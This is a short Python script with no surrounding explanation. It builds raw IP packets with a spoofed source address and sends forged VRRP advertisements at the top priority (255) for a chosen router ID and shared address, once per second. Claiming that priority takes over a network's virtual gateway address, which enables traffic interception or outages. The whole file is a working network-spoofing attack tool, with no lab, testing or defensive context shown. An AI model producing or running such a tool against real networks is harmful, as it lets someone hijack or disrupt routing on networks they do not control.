"""
Args:
    argv[1]: source address the packets claim
    argv[2]: destination address
    argv[3]: TTL the packets carry
    argv[4]: router id
    argv[5]: shared address
    argv[6]: seconds to send, one packet with the highest priority each
"""

import socket
import struct
import sys
import time

SOURCE, DESTINATION, SHARED = (
    socket.inet_aton(sys.argv[number]) for number in (1, 2, 5)
)
TTL, ROUTER_ID, SECONDS = (int(sys.argv[number]) for number in (3, 4, 6))
VRRP = 112


def checksum(data: bytes) -> int:
    total = sum(struct.unpack(f"!{len(data) // 2}H", data))
    total = (total >> 16) + (total & 0xFFFF)
    return ~(total + (total >> 16)) & 0xFFFF


def advert(check: int) -> bytes:
    return struct.pack("!BBBBBBH4s8x", 0x21, ROUTER_ID, 255, 1, 0, 1, check, SHARED)


body = advert(checksum(advert(0)))
header = struct.pack(
    *("!BBHHHBBH4s4s", 0x45, 0, 20 + len(body), 0, 0),
    *(TTL, VRRP, 0, SOURCE, DESTINATION),
)
with socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW) as out:
    for _ in range(SECONDS):
        out.sendto(header + body, (sys.argv[2], 0))
        time.sleep(1)
